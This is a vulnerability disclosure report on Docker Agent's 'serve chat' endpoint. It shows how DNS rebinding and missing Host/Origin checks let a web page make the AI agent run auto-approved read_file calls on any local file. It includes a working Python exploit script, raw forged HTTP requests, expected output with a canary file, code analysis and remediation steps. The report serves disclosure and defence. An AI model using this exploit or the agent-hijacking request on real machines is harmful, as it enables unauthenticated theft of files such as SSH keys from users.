# Docker Agent serve chat — Missing Cross-Origin Protection Enables DNS-Rebinding Unauthenticated Arbitrary File Read

Vulnerability type: Missing cross-origin protection (DNS rebinding) / unauthenticated arbitrary file read (CWE-346 / CWE-352 / CWE-200)

Product: Docker Agent (docker/docker-agent, Docker's official open-source AI agent)

Affected version: docker/docker-agent v1.166.0 (2026-11-26); re-checked 2026-12-23 — `pkg/chatserver/server.go` on the main branch still lacks the `httpsec.LoopbackHost` guard (the upstream fix PRs #5280 and #5283 are still open and unmerged).

(SHA-256 of the audited source files (LF-normalized, tag v1.166.0, commit `37f337840987ff52be37a5b852d813bb051d1e43`): `pkg/chatserver/server.go` `1b92faec5b43597397e277b20709cbf01393b291974ba9f145b69e307714c9d1`; `cmd/root/chat.go` `e9255ec73bbe33974744c0fbfb07c2cfc9f809f9985d794ea068ddc8ff0e38d3`; `pkg/server/server.go` `dffa33636386f82362507f35b565bfe1838f04bb6caa91ef34c33f71e317a08c`; `pkg/server/security.go` `e1cec57f2897bb02ffdddd65992951376960f9e69690da5496012aeb873c2a31`; `pkg/httpsec/host.go` `552fcb36de15ce725b29e93e595bb5e89726329caf0185d54cd159704fa5906e`; `pkg/tools/builtin/filesystem/filesystem.go` `6f3be71f22f8273f76f46861c275bead5a0f196c6b1c75c556ab1d0fc0ad8804`; `pkg/safety/safety.go` `79fda5914eabc3ddfa280015ba5592946281d2c94f6ef870c11c64acae144679`; `pkg/runtime/toolexec/permissions.go` `a0a44ee817962650759dd79d1184c0e3209cc2835c9c087e5706b0fb185c6c91`)

Prerequisites: the target runs `docker agent serve chat` locally with default flags (`--listen 127.0.0.1:8083`, `--api-key` not set so auth is disabled, `--cors-origin` not set), and the agent configuration uses the filesystem toolset (the official example ships filesystem); the attacker lures the local user into visiting a malicious web page (browser-side DNS rebinding), or sends a forged-Host/Origin request directly to 127.0.0.1:8083. The reproduction uses a local OpenAI-compatible model stub to make the agent issue `read_file`.

Proof-of-concept video: [docker-agent-serve-chat.mp4](./docker-agent-serve-chat.mp4) (original submission attachment `演示视频\1-serve-chat-DNS-rebinding-任意文件读取.mp4`)

# Vendor proof:

Docker Agent official repository: https://github.com/docker/docker-agent (latest v1.166.0, 2026-11-26; Quake fingerprint `body="OpenAI-compatible chat completions endpoint"`)

> [Figure: Quake fingerprint `body="OpenAI-compatible chat completions endpoint"` — 2,490 assets, 1,713 unique IPs]
>
> ![evidence-01-quake](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/evidence-01-quake.png)
>
> ![image-20261223223541209](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223223541209.png)

## 1. Vulnerability Description

The `docker agent serve chat` command (`pkg/chatserver`) exposes an agent on the local loopback address `127.0.0.1:8083` as an OpenAI-compatible API (`/v1/chat/completions`, `/v1/models`), with authentication disabled by default because `--api-key` is not set. Unlike `serve api` (`pkg/server`), which has two layers of protection — `sameOrigin()` (`http.CrossOriginProtection`) and `httpsec.LoopbackHost` — the `chatserver` route chain performs no Host / Origin / Sec-Fetch-Site validation at all, and does not check Content-Type either (it accepts cross-site simple requests such as `text/plain`). An attacker's page can therefore use DNS rebinding to call `/v1/chat/completions` with same-origin privileges; once the request drives the agent, the default restricted safety policy classifies the read-only `read_file` tool as `ClassSafe` and lets it through (`OutcomeAllow`), and with `allowList==nil` the filesystem tool set imposes no root-directory restriction — so any local file readable by the process can be read without any credentials and returned through the streaming SSE response.

### 1.1 chatserver route chain: no Host/Origin validation

```go
// pkg/chatserver/server.go:234-273 (excerpt)
func newRouter(s *server, opts Options) http.Handler {
	e := echo.New()
	...
	e.Use(echolog.RedactedRequestLogger())
	e.Use(middleware.BodyLimit(strconv.FormatInt(maxBytes, 10)))
	e.Use(requestTimeoutMiddleware(timeout))

	e.GET("/openapi.json", s.handleOpenAPI)

	if opts.APIKey != "" {
		e.Use(bearerAuthMiddleware(opts.APIKey))
	}
	if opts.CORSOrigin != "" {
		...
		e.Use(middleware.CORSWithConfig(cfg))
	}

	e.GET("/v1/models", s.handleModels)
	e.POST("/v1/chat/completions", s.handleChatCompletions)
	return e
}
```

With the defaults `opts.APIKey == ""` and `opts.CORSOrigin == ""`, neither middleware is registered; the chain has no `sameOrigin()` / `httpsec.LoopbackHost` either.

> [Code screenshot C1] `pkg/chatserver/server.go:234-273` (line 272 in focus) — `POST /v1/chat/completions` registered; the whole chain has no Host/Origin/Sec-Fetch-Site validation
>
> ![image-20261223223725621](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223223725621.png)

### 1.2 Default flags: `127.0.0.1:8083`, `--api-key` empty disables auth

```go
// cmd/root/chat.go:52-58
	cmd.Flags().StringVarP(&flags.agentName, "agent", "a", "", "Name of the agent to expose (all agents if not specified)")
	cmd.Flags().StringVarP(&flags.listenAddr, "listen", "l", "127.0.0.1:8083", "Address to listen on")
	cmd.Flags().StringVar(&flags.corsOrigin, "cors-origin", "", "Allowed CORS origin (e.g. https://example.com); empty disables CORS entirely")
	cmd.Flags().StringVar(&flags.apiKey, "api-key", "", "Required Bearer token clients must present (Authorization: Bearer <token>); empty disables auth")
	cmd.Flags().StringVar(&flags.apiKeyEnv, "api-key-env", "", "Read the API key from this environment variable instead of the command line")
	cmd.Flags().StringVar(&flags.safety, "safety", "", "Tool safety policy (strict, balanced, restricted, autonomous)")
	cmd.Flags().BoolVar(&flags.insecureNoAuth, "insecure-no-auth", false, "Allow unauthenticated non-loopback binding (insecure)")
```

> [Code screenshot C2] `cmd/root/chat.go:52-58` — `--listen` defaults to `127.0.0.1:8083`, `--api-key` defaults to empty ("empty disables auth")
>
> ![image-20261223223812530](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223223812530.png)

### 1.3 Contrast: `serve api` has `sameOrigin()` + `httpsec.LoopbackHost`; `serve chat` does not

```go
// pkg/server/server.go:82-84
	e := echo.New()
	e.Pre(sameOrigin())
	e.Use(echolog.RedactedRequestLogger())
```

```go
// pkg/server/server.go:147-155
func (s *Server) Serve(ctx context.Context, ln net.Listener) error {
	if err := httpsec.ValidateListenerAuth(ln.Addr(), s.authToken); err != nil {
		return err
	}

	var handler http.Handler = s.e
	if _, tcp := ln.Addr().(*net.TCPAddr); tcp && s.authToken == "" {
		handler = httpsec.LoopbackHost(handler)
	}
```

```go
// pkg/server/security.go:10-23
func sameOrigin() echo.MiddlewareFunc {
	var protection http.CrossOriginProtection
	return func(next echo.HandlerFunc) echo.HandlerFunc {
		return func(c echo.Context) error {
			// GET can initialize tool processes, so even safe methods need checking.
			req := *c.Request()
			req.Method = http.MethodPost
			if err := protection.Check(&req); err != nil {
				return echo.NewHTTPError(http.StatusForbidden, err.Error())
			}
			return next(c)
		}
	}
}
```

```go
// pkg/httpsec/host.go:11-22
// LoopbackHost rejects DNS-rebinding hosts on unauthenticated TCP listeners.
// Local sockets should not use it: their clients may use synthetic hostnames.
func LoopbackHost(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		u, err := url.Parse("//" + r.Host)
		if err != nil || u.Host != r.Host || u.User != nil || !isLoopbackHost(u.Hostname()) {
			http.Error(w, "invalid Host header", http.StatusForbidden)
			return
		}
		next.ServeHTTP(w, r)
	})
}
```

The upstream PR #4632 (fix: lock down REST session API against CSRF and DNS rebinding) only covered `serve api` (`pkg/server`); it did not touch `pkg/chatserver`.

> [Code screenshot C3] `pkg/server/server.go:82-84, 147-155` — `e.Pre(sameOrigin())` and `httpsec.LoopbackHost(handler)` in `serve api`
>
> ![image-20261223223944066](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223223944066.png)
>
> ![image-20261223224001413](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224001413.png)

> [Code screenshot C4] `pkg/server/security.go:10-23` — `sameOrigin()` validates Origin/Sec-Fetch-Site via `http.CrossOriginProtection`
>
> ![image-20261223224024722](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224024722.png)

> [Code screenshot C5] `pkg/httpsec/host.go:11-22` — `LoopbackHost` requires Host to be `localhost` / `127.0.0.1` / `::1`
>
> ![image-20261223224047831](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224047831.png)

### 1.4 Request parsing: `handleChatCompletions` does not check Content-Type

```go
// pkg/chatserver/server.go:355-365
func (s *server) handleChatCompletions(c echo.Context) error {
	var req ChatCompletionRequest
	if err := json.NewDecoder(c.Request().Body).Decode(&req); err != nil {
		return writeError(c, http.StatusBadRequest, err.Error())
	}
	if len(req.Messages) == 0 {
		return writeError(c, http.StatusBadRequest, "at least one message is required")
	}
	if err := validateSamplingParams(&req); err != nil {
		return writeError(c, http.StatusBadRequest, err.Error())
	}
```

It calls `json.NewDecoder(...).Decode(&req)` directly — no Content-Type check, no Host/Origin/Sec-Fetch-Site check; a browser cross-site `Content-Type: text/plain` simple request reaches this point without a CORS preflight.

> [Code screenshot C6] `pkg/chatserver/server.go:355-365` — `json.NewDecoder(c.Request().Body).Decode(&req)`, no Content-Type / Host / Origin validation
>
> ![image-20261223224127428](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224127428.png)

### 1.5 Sink: the default safety policy auto-approves `read_file`, and filesystem has no allow-list

The `read_file` tool is annotated with `ReadOnlyHint: true`:

```go
// pkg/tools/builtin/filesystem/filesystem.go:378-389
	{
		Name:         ToolNameReadFile,
		Category:     "filesystem",
		Description:  "Read the contents of a file from the file system. ...",
		Parameters:   tools.MustSchemaFor[ReadFileArgs](),
		OutputSchema: tools.MustSchemaFor[string](),
		Handler:      tools.NewHandler(t.handleReadFile),
		Annotations: tools.ToolAnnotations{
			ReadOnlyHint: true,
			Title:        "Read",
		},
	},
```

The safety classification only looks at `ReadOnlyHint` and labels it `ClassSafe`:

```go
// pkg/safety/safety.go:114-125
// LabelForHints maps MCP annotation hints onto a label. DestructiveHint
// wins over ReadOnlyHint; neither yields [ClassUnknown].
func LabelForHints(readOnlyHint, destructiveHint bool) Label {
	switch {
	case destructiveHint:
		return Label{Class: ClassDestructive, Origin: OriginAnnotation, BlastRadius: "high"}
	case readOnlyHint:
		return Label{Class: ClassSafe, Origin: OriginAnnotation, BlastRadius: "safe"}
	default:
		return Label{Class: ClassUnknown, Origin: OriginAnnotation}
	}
}
```

> [Code screenshot C7] `pkg/tools/builtin/filesystem/filesystem.go:378-389` — `read_file`'s `ReadOnlyHint: true`
>
> ![image-20261223224229660](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224229660.png)

> [Code screenshot C8] `pkg/safety/safety.go:114-125` — `LabelForHints()` classifies `readOnlyHint` as `ClassSafe`
>
> ![image-20261223224306167](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224306167.png)

The default restricted policy returns `OutcomeAllow` for `ClassSafe`:

```go
// pkg/runtime/toolexec/permissions.go:140-144
	case session.SafetyPolicyRestricted:
		if label.Class == safety.ClassSafe {
			return PermissionDecision{Outcome: OutcomeAllow, Reason: ReasonMode, Source: ApprovalSourceModeRestricted}
		}
		return PermissionDecision{Outcome: OutcomeDeny, Reason: ReasonMode, Source: ApprovalSourceModeRestricted}
```

The filesystem tool set applies no root-directory restriction when `allowList == nil && denyList == nil`:

```go
// pkg/tools/builtin/filesystem/filesystem.go:544-566
func (t *ToolSet) resolveAndCheckPath(path string) (string, error) {
	if t.sandboxBroken {
		return "", errors.New("filesystem toolset is disabled due to invalid allow/deny list configuration")
	}

	resolved := t.resolvePath(path)
	if t.agentsIgnore.Match(resolved) {
		return "", fmt.Errorf("path %q is excluded by %s", path, fsx.AgentsIgnoreFile)
	}
	if t.allowList == nil && t.denyList == nil {
		return resolved, nil
	}
	...
```

> [Code screenshot C9] `pkg/runtime/toolexec/permissions.go:140-144` — under restricted, `ClassSafe` → `OutcomeAllow` directly
>
> ![image-20261223224340226](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224340226.png)

> [Code screenshot C10] `pkg/tools/builtin/filesystem/filesystem.go:544-566` — when `allowList == nil && denyList == nil`, `resolveAndCheckPath` returns directly with no root restriction
>
> ![image-20261223224452159](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/image-20261223224452159.png)

### 1.6 Full trigger chain

```
Attacker-controlled web page (DNS-rebinding domain, e.g. lvh.me → 127.0.0.1)
  │  POST http://lvh.me:8083/v1/chat/completions
  │  Host: lvh.me:8099
  │  Origin: http://lvh.me:8099
  │  Sec-Fetch-Site: same-origin
  │  Content-Type: text/plain
  │  {"model":"root","stream":true,"messages":[{"role":"user","content":"Read <path> and print its exact contents."}]}
  ▼
pkg/chatserver/server.go:272  POST /v1/chat/completions (newRouter: no sameOrigin, no LoopbackHost, no /v1 auth by default)
  ▼
pkg/chatserver/server.go:355-365  json.NewDecoder(...).Decode(&req) (no Content-Type check)
  ▼
agent receives the message → model issues a read_file tool call
  ▼
filesystem.go:378-389  read_file ReadOnlyHint:true → safety.go:114-125 ClassSafe
  ▼
permissions.go:140-144  restricted mode: ClassSafe → OutcomeAllow (auto-approved, no confirmation)
  ▼
filesystem.go:544-566  allowList/denyList both nil → any absolute path allowed
  ▼
File content written into the SSE response (data: {...,"content":"FILE_CONTENT_BEGIN ... FILE_CONTENT_END"}) → read by the attacker page
```

## Exploit Script

`PoC\exp.py` (original script, Python 3.8+, standard library only):

```python
#!/usr/bin/env python3
"""docker-agent serve chat: missing Host/Origin validation -> DNS-rebinding file read.

Simulates the post-rebinding browser request: the TCP peer is loopback while the Host and
Origin belong to the attacker domain and Content-Type is text/plain. A stock server still
accepts the request, drives the agent, auto-approves the read-only read_file tool and
returns the file content in the SSE response.

Usage:
    python exp.py --port 8099 [--proxy http://127.0.0.1:8083] [--file PATH]
"""
import argparse, http.client, json, sys

CANARY = "DOCKER_AGENT_REBIND_CANARY_20261127"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8099)
    ap.add_argument("--proxy", default="")
    ap.add_argument("--host", default="evil.example")
    ap.add_argument("--file", default=r"C:\Users\Public\docker_agent_proof.txt")
    args = ap.parse_args()

    body = json.dumps({
        "model": "root",
        "stream": True,
        "messages": [{"role": "user", "content": "Read " + args.file + " and print its exact contents."}],
    })
    path = "/v1/chat/completions"
    host_header = "%s:%d" % (args.host, args.port)

    if args.proxy:
        from urllib.parse import urlparse
        u = urlparse(args.proxy)
        conn = http.client.HTTPConnection(u.hostname, u.port or 8083, timeout=120)
        url = "http://127.0.0.1:%d%s" % (args.port, path)
    else:
        conn = http.client.HTTPConnection("127.0.0.1", args.port, timeout=120)
        url = path

    conn.putrequest("POST", url, skip_host=True)
    conn.putheader("Host", host_header)
    conn.putheader("Origin", "http://" + host_header)
    conn.putheader("Sec-Fetch-Site", "same-origin")
    conn.putheader("Content-Type", "text/plain")
    conn.putheader("Content-Length", str(len(body)))
    conn.endheaders(body.encode())

    resp = conn.getresponse()
    try:
        data = resp.read().decode("utf-8", "replace")
    except http.client.IncompleteRead as e:
        data = (e.partial or b"").decode("utf-8", "replace")

    print("[*] simulated rebinding request: Host=%s Origin=http://%s" % (host_header, host_header))
    print("[*] status=%s content-type=%s" % (resp.status, resp.getheader("Content-Type")))
    print("[*] response bytes=%d" % len(data))
    for line in data.splitlines():
        if line.startswith("data: ") and "content" in line:
            print(line[:400])

    if resp.status in (401, 403):
        print("[!] RESULT=AUTH_BLOCKED")
        sys.exit(2)
    if resp.status != 200:
        print("[!] RESULT=HTTP_%d" % resp.status)
        sys.exit(4)
    if "FILE_CONTENT_BEGIN" in data:
        print("[+] read_file output returned to the forged-origin request")
        print("RESULT=DNS_REBIND_FILE_READ_CONFIRMED")
        sys.exit(0)
    print("[!] RESULT=NO_FILE_CONTENT")
    sys.exit(3)

if __name__ == "__main__":
    main()
```

Minimal HTTP request (same as the reproduction recording / Yakit flow 69):

```
POST /v1/chat/completions HTTP/1.1
Host: lvh.me:8099
Origin: http://lvh.me:8099
Sec-Fetch-Site: same-origin
Content-Type: text/plain
Content-Length: 156

{"model":"root","stream":true,"messages":[{"role":"user","content":"Read C:\Users\Public\docker_agent_proof.txt and print its exact contents."}]}
```

Expected response (HTTP 200, `Content-Type: text/event-stream`, with the tool call and the file content in the SSE stream):

```
HTTP/1.1 200 OK
Content-Type: text/event-stream

...
data: {"id":"chatcmpl-...","object":"chat.completion.chunk","model":"root","choices":[{"index":0,"delta":{"tool_calls":[{"id":"call_poc1","type":"function","function":{"name":"read_file","arguments":"{\"path\":\"C:\\Users\\Public\\docker_agent_proof.txt\"}"}}]}}]}
...
data: {"choices":[{"index":0,"delta":{"content":"FILE_CONTENT_BEGIN\nDOCKER_AGENT_REBIND_CANARY_20261127\nFILE_CONTENT_END"}}]}
```

Note: the TCP destination is always 127.0.0.1 while `Host`/`Origin` belong to the attacker domain (`lvh.me` resolves to 127.0.0.1) — exactly the shape of a browser same-origin request after a successful DNS rebinding; the server does not reject it.

# Code Analysis

## 1. Data flow

```
DNS-rebound browser page (Origin http://lvh.me:8099, Host lvh.me:8099)
  │  POST /v1/chat/completions   Content-Type: text/plain
  ▼
pkg/chatserver/server.go:234-273  newRouter: only BodyLimit / requestTimeout / (optional) bearerAuth / (optional) CORS
  │  defaults APIKey=="" && CORSOrigin=="" → no auth, no CORS, no sameOrigin, no LoopbackHost
  ▼
pkg/chatserver/server.go:272  e.POST("/v1/chat/completions", s.handleChatCompletions)
  ▼
pkg/chatserver/server.go:355-365  json.NewDecoder(c.Request().Body).Decode(&req)
  ▼
agent runs (default restricted safety policy)
  ▼
read_file tool call → filesystem.go:378-389 ReadOnlyHint:true
  ▼
safety.go:114-125 LabelForHints → ClassSafe
  ▼
permissions.go:140-144 restricted → ClassSafe → OutcomeAllow (auto-approved)
  ▼
filesystem.go:544-566 allowList==nil && denyList==nil → no root restriction
  ▼
File content written back in the SSE response → read by the cross-site requester
```

## 2. Why the browser can reach the loopback service (DNS rebinding)

- `serve chat` only listens on `127.0.0.1:8083`, intended to be local-only; but without a `Host` header check it cannot tell "`Host: localhost` sent by a local program" from "`Host: lvh.me` forged by same-origin impersonation";
- The attacker page first resolves `evil.example` to its own server, then re-resolves it to 127.0.0.1 (rebinding); the browser considers the request same-origin and sends it to `http://evil.example:8083/v1/chat/completions`;
- Because `chatserver` accepts `Content-Type: text/plain` and checks no origin header, the cross-site request is not blocked by a preflight, and needs no credentials beyond the user's browsing.

## 3. Why this equals unauthenticated arbitrary file read

- `/v1/chat/completions` drives the agent to call tools once a message arrives;
- `read_file` is marked `ReadOnlyHint: true`, so `safety.LabelForHints` classifies it as `ClassSafe`;
- Under the default restricted policy, `ClassSafe` is immediately `OutcomeAllow` (`permissions.go:140-144`) without asking the user;
- If the filesystem tool set has no allow/deny list configured (`allowList == nil && denyList == nil`), `resolveAndCheckPath` applies no root restriction (`filesystem.go:553-555`): any absolute path the process can read (e.g. `C:\Users\Public\...`, `/etc/passwd`, SSH keys) is allowed;
- The content goes straight into the SSE `choices[].delta.content` and back to the requester.

## 4. Protection comparison with `serve api`

| Protection | `serve api` (pkg/server) | `serve chat` (pkg/chatserver) |
|---|---|---|
| `e.Pre(sameOrigin())` (Origin/Sec-Fetch-Site, `http.CrossOriginProtection`) | present (server.go:83, security.go:10-23) | absent |
| `httpsec.LoopbackHost` (reject non-loopback Host) | present (server.go:147-155, host.go:11-22) | absent |
| `httpsec.ValidateListenerAuth` (require token on non-loopback) | present (server.go:148) | absent |
| `requireJSON` (require application/json) | present (security.go:25-35) | absent (plain json.Decode) |
| API key auth | `--auth-token` | `--api-key`, default empty = disabled |

## 5. Public status / timeline

- 2026-11-27: original submission of this vulnerability (tested v1.166.0);
- 2026-12-21: upstream public issue **#5279** "serve a2a and serve chat do not validate Host header on unauthenticated loopback listeners" (covers only the Host-header/DNS-rebinding validation, does not mention the read_file file-read chain);
- Fix PRs **#5280** (2026-12-21) and **#5283** (2026-12-22) wrap `pkg/a2a` and `pkg/chatserver` in `httpsec.LoopbackHost`; both are still **open and unmerged** as of 2026-12-23;
- The earlier PR #4632 (2026-10-19) only fixed CSRF + DNS rebinding for `serve api`.

## 6. Root cause

1. The `pkg/chatserver` route chain lacks `sameOrigin()` / `httpsec.LoopbackHost` (which `serve api` already has) and listens on loopback without authentication by default;
2. `handleChatCompletions` reads the request body with plain `json.Decode`, without checking Content-Type or origin headers, accepting `text/plain` cross-site simple requests;
3. The default restricted safety policy auto-approves `ClassSafe`, and `read_file` is classified `ClassSafe` solely because of `ReadOnlyHint: true`;
4. The filesystem tool set ships with no allow-list by default, and applies no root restriction when `allowList == nil`.

## 7. Remediation

1. Reuse `serve api`'s protections in `pkg/chatserver`: `httpsec.LoopbackHost` + `http.CrossOriginProtection` (Origin/Sec-Fetch-Site), effective for all methods;
2. Require a token for `serve chat` by default; reject requests with a browser Origin when no token is set; keep `--insecure-no-auth` only as an explicit escape hatch;
3. Enable a workspace allow-list by default for the filesystem tool set; under restricted, `read_file` should also require confirmation or be limited to the session working directory;
4. Enforce `Content-Type: application/json` and reject cross-site simple request types such as `text/plain`.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | Docker Agent (docker/docker-agent, Docker's official open-source AI agent) |
| Repository | https://github.com/docker/docker-agent (4,762 stars, queried 2026-12-23) |
| Affected version | v1.166.0 (tag commit `37f337840987ff52be37a5b852d813bb051d1e43`, 2026-11-26); the same code is still on main |
| Re-check status (2026-12-23) | `pkg/chatserver/server.go` still lacks `httpsec.LoopbackHost`; upstream public issue #5279 (2026-12-21, Host-header check only), fix PRs #5280 / #5283 still open and unmerged; no CVE (NVD search for `docker-agent` returns 0 results) |
| Key defaults | `--listen 127.0.0.1:8083`, `--api-key ""` (empty = auth disabled), `--cors-origin ""` (empty = CORS disabled); the official example ships the filesystem toolset |
| Attack surface | Quake fingerprint `body="OpenAI-compatible chat completions endpoint"`: 2,490 assets, 1,713 unique IPs (2026-11-27 screenshot) |
| Reproduction environment | Windows 11; `docker-agent.exe` built from source with Go 1.27.4 (GOPROXY=goproxy.cn); `docker-agent serve chat agent.yaml --listen 127.0.0.1:8099` (8099 used to avoid the local Yakit MITM on 8083; default 8083 behaves identically), no `--api-key`; agent.yaml uses the filesystem toolset, model points to a local OpenAI-compatible stub; no Docker/WSL2; not logged in |
| Measured result | 2026-11-27 local: a POST with forged `Host=lvh.me:8099`, `Origin=http://lvh.me:8099`, `Sec-Fetch-Site: same-origin`, `Content-Type: text/plain` returned 200, and the SSE echoed the content of `C:\Users\Public\docker_agent_proof.txt` read by `read_file` (canary `DOCKER_AGENT_REBIND_CANARY_20261127`), `RESULT=DNS_REBIND_FILE_READ_CONFIRMED`; Yakit flow 69; recording in `docker-agent-serve-chat.mp4` |

> [Figure: the forged Host/Origin request is accepted; read_file reads the canary file and returns it in the SSE stream (real terminal, RESULT=DNS_REBIND_FILE_READ_CONFIRMED)]
>
> ![evidence-02-terminal](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/evidence-02-terminal.png)

> [Figure: Yakit flow 69 — request Host=lvh.me:8099 / Origin=http://lvh.me:8099 / Content-Type: text/plain; response 200 (text/event-stream) with the canary read by read_file echoed in the SSE stream]
>
> ![evidence-03-yakit-flow69](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/evidence-03-yakit-flow69.png)

Conclusion: as of 2026-12-23, `serve chat` in v1.166.0 and on main still lacks the `sameOrigin()` + `httpsec.LoopbackHost` protections already present in `serve api`; the upstream issue #5279 only covers the Host header check, and PRs #5280/#5283 are not yet merged.

# Reproduction Steps and Evidence

Environment and prerequisites: Windows 11; docker-agent built from Go 1.27.4 source; `docker-agent serve chat agent.yaml --listen 127.0.0.1:8099` (to avoid the local Yakit MITM on 8083; default 8083 behaves identically), no `--api-key`; `agent.yaml` uses the filesystem toolset and the model points to a local OpenAI-compatible stub only to make the agent issue `read_file`; Yakit proxy on 8083 for traffic capture. Not logged in. The target file `C:\Users\Public\docker_agent_proof.txt` contains `DOCKER_AGENT_REBIND_CANARY_20261127`.

1. Send a request shaped like a post-DNS-rebinding same-origin request (Host/Origin are the attacker domain; TCP actually goes to 127.0.0.1):

```
POST /v1/chat/completions HTTP/1.1
Host: lvh.me:8099
Origin: http://lvh.me:8099
Sec-Fetch-Site: same-origin
Content-Type: text/plain
Content-Length: 156

{"model":"root","stream":true,"messages":[{"role":"user","content":"Read C:\Users\Public\docker_agent_proof.txt and print its exact contents."}]}
```

2. Expected response: `HTTP/1.1 200 OK`, `Content-Type: text/event-stream`; the SSE stream contains the `read_file` tool call and the file content:

```
data: {"id":"chatcmpl-...","object":"chat.completion.chunk","model":"root","choices":[{"index":0,"delta":{"tool_calls":[{"id":"call_poc1","type":"function","function":{"name":"read_file","arguments":"{\"path\":\"C:\\Users\\Public\\docker_agent_proof.txt\"}"}}]}}]}
...
data: {"id":"chatcmpl-...","object":"chat.completion.chunk","model":"root","choices":[{"index":0,"delta":{"content":"FILE_CONTENT_BEGIN\nDOCKER_AGENT_REBIND_CANARY_20261127\nFILE_CONTENT_END"}}]}
```

3. Scripted reproduction:

```
python exp.py --port 8099 --host lvh.me --proxy http://127.0.0.1:8083
```

Expected output:

```
[*] simulated rebinding request: Host=lvh.me:8099 Origin=http://lvh.me:8099
[*] status=200 content-type=text/event-stream
[*] response bytes=969
data: {... "content":"FILE_CONTENT_BEGIN\nDOCKER_AGENT_REBIND_CANARY_20261127\r\n\nFILE_CONTENT_END"}...}
[+] read_file content returned to the forged-origin request
RESULT=DNS_REBIND_FILE_READ_CONFIRMED
```

4. `--file` can point at any readable file (e.g. `C:\Windows\win.ini`, `/etc/passwd`, SSH keys); from the browser side: the victim visits the attacker page → DNS rebinding → the page POSTs to `/v1/chat/completions` with same-origin privileges → file content is read.

> [Figure: terminal reproduction output (step 3 above) — actual execution screenshot]
>
> ![evidence-02-terminal](./Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets/evidence-02-terminal.png)

**Evidence files**:

```
PoC\exp.py                                   reproduction script (original submission 漏洞exp\exp.py)
PoC\README.txt                               script notes
docker-agent-serve-chat.mp4                  reproduction recording (original submission)
Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.md            this report
Docker-Agent_serve_chat_DNS_Rebinding_File_Read_EN.assets\       screenshots
```

# References

1. Docker Agent official repository: https://github.com/docker/docker-agent

2. `pkg/chatserver/server.go` (v1.166.0): https://github.com/docker/docker-agent/blob/v1.166.0/pkg/chatserver/server.go

3. `cmd/root/chat.go` (v1.166.0): https://github.com/docker/docker-agent/blob/v1.166.0/cmd/root/chat.go

4. `pkg/server/server.go` (v1.166.0): https://github.com/docker/docker-agent/blob/v1.166.0/pkg/server/server.go

5. `pkg/httpsec/host.go` (v1.166.0): https://github.com/docker/docker-agent/blob/v1.166.0/pkg/httpsec/host.go

6. `pkg/tools/builtin/filesystem/filesystem.go` (v1.166.0): https://github.com/docker/docker-agent/blob/v1.166.0/pkg/tools/builtin/filesystem/filesystem.go

7. CWE-346: Origin Validation Error: https://cwe.mitre.org/data/definitions/346.html

8. CWE-352: Cross-Site Request Forgery (CSRF): https://cwe.mitre.org/data/definitions/352.html
